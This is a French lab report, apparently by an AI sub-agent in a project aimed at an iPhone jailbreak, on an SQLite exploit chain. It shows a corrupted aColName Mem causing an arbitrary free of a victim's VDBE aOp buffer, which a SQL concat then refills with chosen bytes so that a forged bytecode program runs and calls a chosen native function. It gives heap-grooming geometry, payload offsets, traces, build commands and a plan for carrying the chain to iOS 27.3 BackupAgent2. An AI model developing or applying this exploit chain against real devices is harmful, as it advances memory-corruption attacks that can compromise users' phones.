# arbwrite-xz — de la libération arbitraire à l'écriture à contenu choisi : `aColName` corrompu → `free(Vdbe.aOp)` → réallocation SQL (concat) → **programme VDBE forgé exécuté** (labo XZone)

Sous-agent « arbwrite-xz », vague 30, 2026-12-28. Périmètre : `Nobreak/agents/arbwrite-xz/` et
scratch `/tmp/arbwrite-xz/`. Aucun autre fichier du dépôt modifié, aucun commit/push,
**aucun test iPhone** (directive humaine `COM.md` `d367d03` : labo Linux x86_64 seulement).

Statut : **laboratoire Linux x86_64**, SQLite 3.54.0 vanilla, `-DNDEBUG`, **modèle XZone « arène »
`xz_arena.c`** repris de `agents/acolname-lab` (copies : `sim_arb.c`, `xz_arena.c`, `patch_sim_xz.py`,
`xz_sim.h`, `flags.txt`, `tools/{build_acol_db.py,mkpayload.py,gen_vec1_512.py}`,
`data/leaf_template.hex`). Rien n'est exécuté sur iPhone ; aucun exploit arm64e.

---

## 0. Réponse courte

| # | Question de la mission | Réponse | Statut |
| --- | --- | --- | --- |
| 1 | La chaîne « libération arbitraire (Mem corrompu → `free(victime)`) PUIS réallocation même classe avec des octets choisis par l'attaquant » se démontre-t-elle sous XZone ? | **OUI, de bout en bout, avec effet observable.** Base piégée `acolname-lab` réglage B (`n480=92, nwarm=29, nftc=37, content-before=33, content-after=1`) : le débordement public de 57 o (`17ca6256`) écrit dans `aColName[0]` (`Mem` de 640/560 o) `flags=MEM_Null (0x01)`, `szMalloc=2400`, `zMalloc=victime`, `xDel=0`. Au rollback FTS5, `releaseMemArray` → `sqlite3DbNNFreeNN(db, zMalloc)` = **`nb_free(victime)`** (trace `XZALLOC op=F ptr=0x600000060000 … alive=0`). Ensuite l'instruction SQL `S = SELECT X'<hex 2300>' \|\| ''` (préparée AVANT le VACUUM) fait `OP_Concat` → `sqlite3VdbeMemGrow(pOut, 2302)` → requête **2304 o, classe 2560** → **le bloc libéré est repris** (trace `op=M ptr=0x600000060000 req=2304 alive=1`) et rempli avec les 2300 octets choisis. `STEP_S rc=100 len=2300 match_v_aop=1`. | **Mesuré** (labo) |
| 2 | Quelle victime et quel effet observable ? | **Victime = le tableau `aOp` (2400 o, classe 2560) du `Vdbe` d'un statement `V` préparé avant le VACUUM** (`SELECT 1,2,…,30`, nOp=35, nOpAlloc=60, nMem=31). Quand le buffer de `S` se pose sur `V->aOp`, `V` exécute le **programme VdbeOp forgé** contenu dans le blob : variante `func` = `Integer r1=0x4142 ; Integer r2=0x4344 ; Integer r3=0x4546 ; Function p2=1 p3=4 p4=ctx(aop+0x100) ; Halt` avec `sqlite3_context` forgé dans le même bloc (`pFunc=aop+0x180`, `argc=3`) et `FuncDef` forgé (`nArg=3`, `xSFunc=arb_probe`). Résultat : `STEP_V rc=101 (SQLITE_DONE) probe_calls=1 a0=0x4142 a1=0x4344 a2=0x4546 ctx=0x600000060100`, `NB_ARB_PROBE call=1 … argc=3`. Variante `result` : `Integer 0x777 ; ResultRow ; Halt` → **`sqlite3_step(V)=SQLITE_ROW`, `sqlite3_column_int64(V,0)=0x777`** lu par l'API publique. | **Mesuré** (labo) |
| 3 | Contrôles négatifs ? | (a) payload `flags=0` : pas de `free`, `STEP_S match_v_aop=0`, `V` exécute son programme d'origine (`rc=100 col0=1 probe_calls=0`), `ARB_END probe_calls=0` ; (b) variante `result` : `probe_calls=0` ; (c) le run est **déterministe** (2 exécutions identiques, adresses comprises). | **Mesuré** |
| 4 | Le pointeur `db` de la charge doit-il être le vrai `sqlite3*` ? | **Non (dans le modèle)** : avec `Mem.db` = un **tampon factice de 4096 o tout à zéro** (adresse connue), la chaîne marche pareil (`fakedb` : `match_v_aop=1`, `probe_calls=1`, args identiques, **0 « bad free »**). Avec le vrai `db1` (0x600000004000) : 0 « bad free » aussi. Les autres `Mem` de l'`aColName` (1..9) ne déclenchent aucune libération. | **Mesuré** |
| 5 | Faut-il une adresse connue (fuite) ? | **Oui : l'adresse absolue de la victime (`zMalloc`) est dans la charge** (pointeur 64 bits). Le `db` peut être un tampon zéro à adresse connue. Au labo : arène XZone mappée à base fixe `0x600000000000` + binaire `-no-pie` → `leak` (mêmes 2 statements préparés) donne `db=0x600000004000`, `v_aop=0x600000060000`, `probe=0x41e7de`, reproduits à l'identique au run d'attaque (vérifié). **Sur 27.3, aucune fuite actuelle ne donne une adresse de `Vdbe`/`aOp`** : `bytecode()` donne `Fts5Table*` (`vtab:%p`), `fts3_tokenizer` la base `libsqlite3`, `dyn-read` lit des pointeurs à `vtab+K` (`pModule` → slide). Piste : `Fts5Table*` (fuité) → `pConfig` (+0x18) par `dyn-read` → `Fts5Config` (256 o, classe 256, alloué par `sqlite3_malloc64` donc hors lookaside) comme victime (hypothèse, §4). | **Analyse** + hypothèse |
| 6 | Verdict pour la chaîne | **Nouvelle étape labo : une écriture à contenu choisi (pas seulement des varints/dwords) sur un objet vivant de classe 2560, suivie d'une exécution de programme VDBE forgé et d'un appel natif `fn(ctx, argc, argv)` choisi.** C'est la combinaison de la libération arbitraire (`agents/memxdel-lab`) et du débordement public `17ca6256` (`agents/acolname-lab`). Ce n'est pas une exécution de code arbitraire sur appareil : sur stock il faut une fuite d'adresse de la victime, `xSFunc` reste un pointeur signé PAC (`arb_probe` = sonde labo x86_64 `-no-pie`), et l'univers signé ne contient pas de cible utile pour un premier appel (résultats vagues 25–29 inchangés). **Toujours pas de jailbreak/TrollStore.** | — |

---

## 1. Méthode et builds

- **Harnais `sim_arb`** (`sim_arb.c`) : inclut **l'amalgame patché `sqlite3_xz.c`**
  (`patch_sim_xz.py` : `SQLITE_MALLOC/FREE/REALLOC/MALLOCSIZE` → `nb_malloc/nb_free/nb_realloc/nb_size`
  = modèle XZone ; + marqueurs `NBMERGE`/`nb_report_overflow` de `acolname-lab`) dans la même unité
  de compilation, ce qui donne accès aux internes (`Vdbe *`, `aOp`, `nOp`, `nMem`, `sqlite3_context`,
  `FuncDef`). `xz_arena.c` = copie d'`acolname-lab` avec **deux ajouts** : arène mappée à base fixe
  (`XZ_ARENA_BASE = 0x600000000000`, `MAP_FIXED_NOREPLACE`, labo seulement) et helper
  `nb_ptr_info(ptr, &req, &block, &alive)`. `-O1 -g -DNDEBUG -D_GNU_SOURCE -no-pie -rdynamic`,
  lié à `xz_arena.o` (`-lpthread -ldl -lm`). Handler `SIGSEGV/SIGBUS/SIGABRT/SIGILL/SIGFPE` qui
  imprime `SIM_FAULT sig=… addr=… rip=…` (debug).
- **Deux connexions** (fait mesuré) : la base piégée ne se charge QUE sous `VACUUM`
  (`SQLITE_WriteSchema`) ; un `sqlite3_prepare_v2` sur `db1` (base piégée, READONLY) échoue
  `rc=11 malformed database schema (p1)`. Donc `V` et `S` sont préparés sur une **deuxième
  connexion propre `dbAux = :memory:`** (même processus, donc même allocateur XZone). `db1` =
  `sqlite3_open_v2(base_piégée, READONLY)` + `VACUUM main INTO <out>` (aucun PRAGMA).
- **Statement `S`** : `SELECT X'<hex de 2300 octets>' || ''` (2 014 caractères de SQL, littéral
  binaire `X'…'` ou char). À `prepare` : `OP_Blob` (`p4` = 2300 o, classe 2560) et `aOp` de `S`
  (1000 o → lookaside). À `step` : `OP_Concat` avec `''` → `sqlite3VdbeMemGrow(pOut, nByte+2)` →
  `sqlite3DbMallocRawNN(db, 2302)` → arrondi 8 → **nb_malloc(2304) → classe 2560**, contenu = les
  2300 octets du blob + 2 zéros. `sqlite3_column_blob(S,0)` renvoie ce buffer ; le harnais compare
  son adresse à `V->aOp`.
- **Statement `V`** (victime) : `SELECT 1,2,…,30` (`ARB_VSQL`), 35 opcodes, `nOpAlloc=60`,
  `nMem=31`. Pourquoi 60 et pas 25 : voir §3.2 (lookaside 1200 par défaut).
- **Base piégée** : `tools/build_acol_db.py` (copie d'`acolname-lab`), `--n480 92 --nwarm 29
  --nftc 37 --content-before 33 --content-after 1`, `--payload-file` = 49 o
  (`tools/mkpayload.py` : `flags=0x0001`, `db`, `szMalloc=2400`, `zMalloc=victime`, `xDel=0`,
  `byte56=0` ; `z=n=enc=eSubtype=0`). Base construite par le CLI `sqlite3_354` (3.54.0).
- **Blob forgé** : `tools/mkforge.py` (variantes `func` et `result`, constantes
  `OP_Integer=72, OP_Function=67, OP_Halt=71, OP_ResultRow=85, P4_FUNCCTX=-14` ; `Op` = 40 o,
  `sqlite3_context` : `pOut@0 pFunc@8 pMem@16 pVdbe@24 iOp@32 isError@36 enc@40 skipFlag@41 argc@42
  argv@48` ; `FuncDef` : `nArg@0 i16, funcFlags@4, pUserData@8, pNext@16, xSFunc@24, xFinalize@32,
  xValue@40, xInverse@48, zName@56, u@64`, 72 o).
- **Rejeu** : `sh build.sh` (~1–2 min depuis zéro) puis `sh run_all.sh` → **exit 0, 37 « ok »,
  0 FAIL** (`logs/run_all.txt`, `logs/check.txt`).

---

## 2. Faits mesurés (labo, 3.54.0, `-DNDEBUG`, XZone arène)

### 2.1 Résumé des cas (`tools/check.py`)

| Cas | Payload (Mem[0]) | `STEP_S` | `STEP_V` | `NB_ARB_PROBE` | bad free |
| --- | --- | --- | --- | --- | --- |
| `main` (var. `func`) | `flags=1, szMalloc=2400, zMalloc=v_aop, db=db1` | `rc=100 len=2300 buf=0x600000060000 match_v_aop=1` | `rc=101 (DONE) probe_calls=1 a0=0x4142 a1=0x4344 a2=0x4546 ctx=0x600000060100` | `call=1 ctx=0x600000060100 argc=3 a0=0x4142 …` | 0 |
| `main2` (rejeu) | idem | idem | idem | idem | 0 |
| `nofree` (contrôle) | `flags=0, szMalloc=0, zMalloc=0` | `rc=100 match_v_aop=0 buf=0x60000005d400` | `rc=100 col0=1 probe_calls=0` | aucun | 0 |
| `fakedb` | `flags=1, szMalloc=2400, zMalloc=v_aop, db=0x5303c0` (tampon zéro 4096 o) | `match_v_aop=1` | `rc=101 probe_calls=1` args idem | `call=1 argc=3` | 0 |
| `result` (var. `result`) | comme `main` | `match_v_aop=1`, `AOP_HEAD 48 00 00 00 77 07 00 00` | `rc=100 col0=1911 (0x777) probe_calls=0` | aucun | 0 |

Adresses du run de référence (identiques dans `leak`, `main`, `main2`, `nofree`, `fakedb`, `result`,
`trace`) : `db=0x600000004000`, `db_aux=0x600000004380`, `v_aop=0x600000060000`,
`fake_db=0x5303c0`, `probe=0x41e7de` ; géométrie du débordement : `out.p=0x6000004c7e00`
(chunk 512 bidx 31), `XZARENA end=0x6000004c8000 == chunk=177 binblk=640 slot0_seq=119816
slot0_req=560 slot0_alive=1` (l'`aColName` de 2 colonnes = 560 o, bac 640) ; `XZOVERFLOW
rowid=57 … out.n=549 … len=20 write_end=569 beyond_block=57`.

### 2.2 Chronologie exacte (trace `NB_LOG=1 NB_LOG_MIN=2000 NB_REPORT=1`, cas `trace`)

```text
XZOVERFLOW rowid=57 out.p=0x6000004c7e00 out.n=549 nSpace=512 block=512 zone=tiny chunk=176 bidx=31 len=20 write_end=569 beyond_block=57
XZARENA tag=overflow end=0x6000004c8000 == chunk=177 binblk=640 size=16384 slot0_seq=119816 slot0_req=560 slot0_alive=1
XZALLOC seq=136026 op=F ptr=0x600000060000 binblk=2560 zone=tiny chunk=18 bidx=0 req=2400 block=2560 alive=0   <- free(victime) au rollback
XZALLOC seq=136272 op=M ptr=0x600000060000 binblk=2560 zone=tiny chunk=18 bidx=0 req=2304 block=2560 alive=1   <- OP_Concat (SQL) reprend le bloc
XZALLOC seq=136273 op=F ptr=0x600000060000 binblk=2560 zone=tiny chunk=18 bidx=0 req=2304 block=2560 alive=0   <- libération unique à la fin du harnais
```

- La libération `op=F seq=136026` est bien celle du `Mem[0]` corrompu : `releaseMemArray` lit
  `db = p->db` (notre champ), teste `p->flags&(MEM_Agg|MEM_Dyn)` (0x0001 → non), puis
  `else if( p->szMalloc ) sqlite3DbNNFreeNN(db, p->zMalloc)` (2400 ≠ 0) → `nb_free(0x600000060000)`.
- La réallocation `op=M seq=136272` est **la toute première allocation de classe 2560 après le
  free** : `S` (déjà préparé) n'a rien alloué d'autre avant `OP_Concat`.
- Après `STEP_V`, le harnais détache le bloc de `V` (`pV->aOp=0; nOp=0; nOpAlloc=0`, nettoyage
  labo : le bloc appartient maintenant au résultat de `S`), puis finalise `S` puis `V` → une seule
  libération (`seq=136273`), pas de double free, pas de `bad free`.

### 2.3 Le programme forgé s'exécute bien dans le `Vdbe` de `V`

- `STEP_V rc=101` (`SQLITE_DONE`, produit par `OP_Halt p1=0`) ; `OP_Function` (vanilla 3.54.0) :
  `pCtx = pOp->p4.pCtx` (assert `p4type==P4_FUNCCTX` compilée hors `-DNDEBUG`), `pOut=&aMem[p3=4]`,
  `if( pCtx->pOut != pOut ){ pCtx->pVdbe=p; pCtx->pOut=pOut; pCtx->enc=encoding;
  for(i=argc-1;i>=0;i--) pCtx->argv[i]=&aMem[p2+i]; }` puis
  `(*pCtx->pFunc->xSFunc)(pCtx, pCtx->argc, pCtx->argv)`.
- Le `sqlite3_context` forgé est à `aop+0x100` (dans le bloc réalloué) : `pFunc=aop+0x180`,
  `argc=3`, le reste à zéro (SQLite remplit lui-même `pVdbe/pOut/enc/argv[0..2]` avec
  `&aMem[1..3]`). `FuncDef` forgé à `aop+0x180` : `nArg=3`, `xSFunc=arb_probe` (0x41e7de).
  La sonde lit `sqlite3_value_int64(argv[i])` → 0x4142 / 0x4344 / 0x4546.
- Variante `result` : `OP_ResultRow p1=1 p2=1` → `sqlite3_step(V)` renvoie `SQLITE_ROW` et
  `sqlite3_column_int64(V,0)` renvoie **1911 (0x777)** : la valeur de retour du statement `V` est
  entièrement pilotée par les octets venus de SQL.

### 2.4 Le tampon factice `db` suffit (modèle)

Avec `Mem[0].db = 0x5303c0` (`char arb_fake_db[4096]` en `.bss`, tout à zéro) : `releaseMemArray`
lit `db->pnBytesFreed` = 0 ; `sqlite3DbNNFreeNN(fake, 0x600000060000)` : `(uptr)p <
fake->lookaside.pEnd (0)` faux → `pnBytesFreed==0` → `sqlite3_free(p)` = `nb_free(victime)`.
Résultat identique à `main`, **0 bad free** : les `Mem[1..9]` de l'`aColName` ne libèrent rien
(pas de `szMalloc`/`MEM_Dyn`), contrairement aux noms de colonnes d'un `SELECT 1,2` de
`memxdel-lab` (lookaside). Donc la charge n'exige pas de connaître le `sqlite3*`.

---

## 3. Contraintes XZone mesurées et règles du modèle

### 3.1 Ce que fait `free()` dans `xz_arena.c` (`sim_arb xztest`)

```text
XZTEST alloc2400 ptr=0x600000000000 known=1 req=2400 block=2560 alive=1
XZTEST after_free known=1 alive=0
XZTEST realloc2400 ptr=0x600000000000 same_after_free=1
XZTEST alloc_after_double_free same=1 (freelist pushed once)
XZTEST done
stderr: XZSIM: bad free ptr=0x600000000000   (double free)
        XZSIM: bad free ptr=0x600000000008   (pointeur intérieur)
```

- **Bloc vivant, pointeur exact de début** → `alive=0`, placement dans la liste libre **LIFO du
  chunk** (tiny : `cookie = 0x1234abcd9876fedc ^ ptr` + `link = 0x5a5a5a5a5a5a5a5a` aux 16 premiers
  octets ; bloc remis à zéro au free seulement si `block ≤ 1024`, donc pas pour 2560) et la
  prochaine allocation de la même classe **reprend le pointeur** (vérifié `same_after_free=1`).
  L'allocation renvoie le bloc après `memset(p,0,16)` ; la copie SQL réécrit tout depuis l'offset 0.
- **Bloc déjà libéré (double free)** → `XZSIM: bad free` ; le modèle n'empile pas une deuxième
  fois. **Pointeur intérieur / non alloué par le modèle** (ex. slot de lookaside, `ctx` forgé
  `aop+0x100`, `a+8`) → `XZSIM: bad free` et **retour silencieux** : c'est une tolérance du modèle
  (sur un vrai XZone : corruption/abort). C'est pour cela que le harnais détache `pV->aOp` avant
  finalisation ; et c'est une **limite** : la chaîne réelle ne doit pas finaliser `V` (ni passer un
  pointeur intérieur à `free`) pour rester propre.
- **Classes** (40 bacs exacts, `bin_table` de `xz_arena.c`) : 16, 32, 48, 64, 80, 96, 112, 128,
  160, 192, 224, 256, 320, 384, 448, 512, 640, 768, 896, 1024, 1280, 1536, 1792, 2048, **2560**,
  3072, 3584, 4096, 5120, 6144, 7168, 8192, 10240, 12288, 14336, 16384, 20480, 24576, 28672,
  32768 ; puis multiples de 16 Kio. Chunks tiny = 16 Kio (`block ≤ 4096`, ex. 2560 → 6 blocs/chunk),
  small = 64 Kio, large = mmap par bac. Ici : classe **2560**, chunk 18, bloc 0.
- **Arène contiguë** (comme `acolname-lab`) : les chunks sont taillés dans une arène unique ;
  base **fixée** ici à `0x600000000000` pour rendre toutes les adresses déterministes entre le run
  `leak` et le run `attack`.

### 3.2 Porte du lookaside (piège mesuré, décisif pour le choix de la victime)

- 3.54.0 par défaut : **lookaside deux tailles `1200,40`** → 30 slots de 1200 o + 93 slots de 128 o
  par connexion (48 Kio, alloué dans un gros bloc hors arène). `sqlite3DbMallocRawNN` sert d'abord
  le lookaside pour `n ≤ 1200`.
- **Conséquence mesurée** : sur `dbAux` propre, le premier `aOp` de `V` (1000 o = 25×40) va dans un
  slot de lookaside de 1200 o (`v_nopalloc=30`, `known_in_xzone=0`, adresse `0x7d0d…`) → une
  victime `aOp` de 1000 o **n'existe pas** dans XZone. Avec un `V` de 30 colonnes (nOp=35), le
  `growOpArray` double 30→60 slots = **2400 o** → `nb_malloc(2400)` → **XZone classe 2560**
  (`nOpAlloc=60`, `known_in_xzone=1`). C'est le choix retenu.
- `S` (`SELECT X'…' || ''`) a un `aOp` de 8 opcodes → reste dans le lookaside (`s0_nopalloc=30`) ;
  son littéral `OP_Blob` (2300 o) et son résultat `OP_Concat` (2304 o) sont, eux, en XZone classe 2560.

### 3.3 Détail de géométrie (découvert en mettant au point le harnais)

- La **longueur du chemin** du fichier `.db` ouvert (copié en `zFilename` par btree/pager) décale
  toutes les allocations suivantes de l'arène. Tous les fichiers de base de `tools/check.py` ont
  donc un chemin de **longueur identique** (`cases/d_<12 car>.db`) ; un écart d'un caractère change
  `db_aux` et donc `v_aop`. Le contenu de la charge, lui, ne change rien (mêmes tailles).

---

## 4. Adresse connue, fuites existantes, pistes (analyse, non mesuré)

- **Ce que la charge exige** : (1) `zMalloc` = adresse absolue de la victime ; (2) `db` = pointeur
  lisible vers une zone à zéro (ou le vrai `sqlite3*`). Rien d'autre n'est requis (le reste du
  `Mem` est neutralisé par la feuille : `flags=0x01`, `n=0`, `z=0`, `xDel=0`).
- **Au labo** : base d'arène fixe + `-no-pie` = adresse « fuitée » par le run `leak` (mêmes 2
  statements préparés, mêmes longueurs de chemins). Sur appareil, il faut une vraie fuite.
- **Fuites actuelles (vagues 24–29)** : `bytecode()` → `vtab:%p` = adresse du `Fts5Table` d'une
  table FTS5 (dans le même `VACUUM main INTO` READONLY) ; `dyn-read` relit des pointeurs à
  `vtab+K` (`pModule`, 8 o reconstitués par 2–3 varints → base/slide `libsqlite3`) ; pas de fuite
  d'un `Vdbe`, d'un `aOp` ni d'un `sqlite3*`.
- **Piste cohérente avec les fuites existantes** (hypothèse) : victime = **`Fts5Config`**
  (256 o → classe 256 ; alloué par `sqlite3Fts5MallocZero` → `sqlite3_malloc64(256)` → XZone,
  **hors lookaside**). Chaîne d'adresses : `Fts5Table*` (fuite `bytecode()`) → `pConfig` à
  `Fts5Table+0x18` (offset Apple statique `agents/apple-offsets` ; layout 3.54.0 :
  `sqlite3_vtab base` 24 o, `pConfig` +0x18, `pIndex` +0x20) par `dyn-read` (si `K=24` est lisible).
  `Fts5Config` contient `Fts5TokenizerConfig t` (3.54.0 : `pTok`, `pApi2`, `pApi1`, `azArg`,
  `nArg`, `ePattern`, `pLocale`, `nLocale`) : écraser `t.pTok`/`t.pApi1`/`t.pApi2` par des octets
  choisis donnerait un appel via `pApi1->xTokenize` au prochain `MATCH`. Reste à trouver un
  **allocateur SQL de classe 256 hors lookaside** (ex. `sqlite3Fts5Strndup` / `Fts5Buffer` —
  contenu alors contraint par le format FTS5, ou `sqlite3_malloc64` d'une autre VTAB) : **non
  démontré ici**. Le `Fts5Table` lui-même (40 o, classe 48) est aussi hors lookaside mais petit.
- **Ce que cela ne donne pas** : toujours pas de contournement PAC/AMFI (un `xSFunc` choisi doit
  être un pointeur signé valide), pas de `dlopen`, pas d'écriture root à contenu choisi, pas de
  persistance. Les 5 440 slots portables de l'univers signé restent la limite connue.

---

## 5. Hypothèses, limites, échecs

**Faits (mesurés, labo x86_64, SQLite 3.54.0, `-DNDEBUG`, modèle XZone arène)**
- Débordement 57 o → `aColName[0]` → `nb_free(0x600000060000)` (trace `op=F seq=136026`).
- Réallocation SQL (`OP_Concat`, 2304 o classe 2560) = même pointeur (`op=M seq=136272`,
  `STEP_S match_v_aop=1`).
- `V` exécute le programme forgé : `arb_probe(ctx,3,argv)` appelé (args 0x4142/0x4344/0x4546) ;
  variante `result` : `sqlite3_column_int64(V,0)=0x777`.
- Contrôles `nofree` et `fakedb` ; déterministe (main = main2) ; 0 bad free ; 37 vérifs
  `run_all.sh` exit 0.

**Hypothèses (non vérifiées)**
- Transposition à 27.3 : `Mem` 64 o (le débordement de 57 o couvre 0..0x38, tous les champs
  utilisés ici : flags +0x14, db +0x18, szMalloc +0x20, zMalloc +0x28, xDel +0x30), `Vdbe`/`Op`
  Apple (mêmes tailles supposées : `aOp` 40 o/op — cadre Apple à confirmer par désassemblage) ;
  `xSFunc`/`xDel`/`free` réels sont PAC/signés.
- La géométrie de tas réelle de BackupAgent2 27.3 (arène, chunks, lookaside utilisé) reste inconnue
  (pas de mesure appareil, `d367d03`).
- Piste `Fts5Config` (§4) : `dyn-read` à `K=24`, classe 256 et allocation SQL contrôlée non testés.

**Limites / échecs / pièges**
- Premier montage (V = `SELECT 1,2,3,4,5,6`, `aOp` 1000 o) : **échec** — `aOp` dans le lookaside
  1200 o, pas dans XZone (`known_in_xzone=0`, `nOpAlloc=30`) ; corrigé par V à 30 colonnes (60 slots).
- `sqlite3_prepare_v2` sur la base piégée (`db1`) échoue (`rc=11 malformed database schema (p1)`) :
  les statements doivent être préparés sur une autre connexion (`dbAux`) avant le VACUUM.
- Adresses sensibles à la longueur du chemin `.db` (§3.3) : chemins de longueur égale obligatoires.
- Le modèle XZone ignore les `free` invalides (`bad free` sur stderr) : un pointeur intérieur
  (`ctx=aop+0x100` si `p4type=-14` est finalisé, ou `aOp` finalisé après réutilisation) passerait
  inaperçu au labo mais tuerait le processus réel. Nettoyage labo : `pV->aOp=0` avant finalize.
- Mesure `trace` : `NB_LOG` imprime `req=2304` (arrondi 8 de 2302) et non 2302.
- `s0_aop` (dans le lookaside de `dbAux`, mmap séparé) varie avec l'ASLR : seule l'arène fixe est
  déterministe (comparaison `main`/`main2` faite hors `s0_aop`).
- Aucun test iPhone ; binaire `-no-pie` sans PAC ; sonde `arb_probe` = adresse fixe de labo ;
  aucune démonstration sur le binaire Apple 27.3.

---

## 6. Reproduction et fichiers

```sh
cd Nobreak/agents/arbwrite-xz
sh build.sh                      # /tmp/arbwrite-xz/work : sqlite3_354 + sim_arb (~1-2 min)
sh run_all.sh                    # rejeu complet, exit 0 (37 ok) -> logs/run_all.txt
WORK=/tmp/arbwrite-xz/work python3 tools/check.py   # détail des cas
# cas isolés :
./work/sim_arb xztest            # sémantique brute du modèle XZone
./work/sim_arb leak   <db> <blob2300.bin>          # adresses (ARB_VSQL='SELECT 1,2,...,30')
./work/sim_arb attack <db> <out.db> <blob_forge.bin>
```

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `build.sh` | builds : `sqlite3_354` (CLI, amalgame 3.54.0), `sim_arb` (`sim_arb.c` inclut `sqlite3_xz.c` patché + `xz_arena.c`, `-DNDEBUG -no-pie`) |
| `run_all.sh` | rejeu complet (exit 0 attendu) → `logs/run_all.txt` |
| `sim_arb.c` | harnais : modes `xztest`, `leak`, `attack` ; sonde `arb_probe` ; tampon `arb_fake_db` ; handler de faute |
| `xz_arena.c`, `xz_sim.h`, `patch_sim_xz.py`, `flags.txt` | modèle XZone (copie `acolname-lab`) + base d'arène fixe `0x600000000000` et `nb_ptr_info` |
| `tools/build_acol_db.py`, `tools/mkpayload.py`, `tools/gen_vec1_512.py`, `data/leaf_template.hex` | base piégée `acolname-lab` (copies inchangées) |
| `tools/mkforge.py` | blob forgé 2300 o : variantes `func` (Integer×3, Function, Halt + ctx/FuncDef forgés) et `result` (Integer 0x777, ResultRow, Halt) |
| `tools/check.py` | 8 étapes, 37 vérifications (xztest, leak, main, main2, nofree, fakedb, result, trace) |
| `logs/check.txt`, `logs/run_all.txt` | sorties du rejeu |
| `logs/main.out`, `logs/nofree.out`, `logs/fakedb.out`, `logs/result.out`, `logs/trace_main_excerpt.txt` | extraits des runs (sans les lignes `XZOVERFLOW` redondantes) |

Non versionné (`/tmp/arbwrite-xz/`) : binaires, `sq354`, `sqlite3_xz.c` généré, bases `.db`,
sorties complètes, `blob_*.bin`.
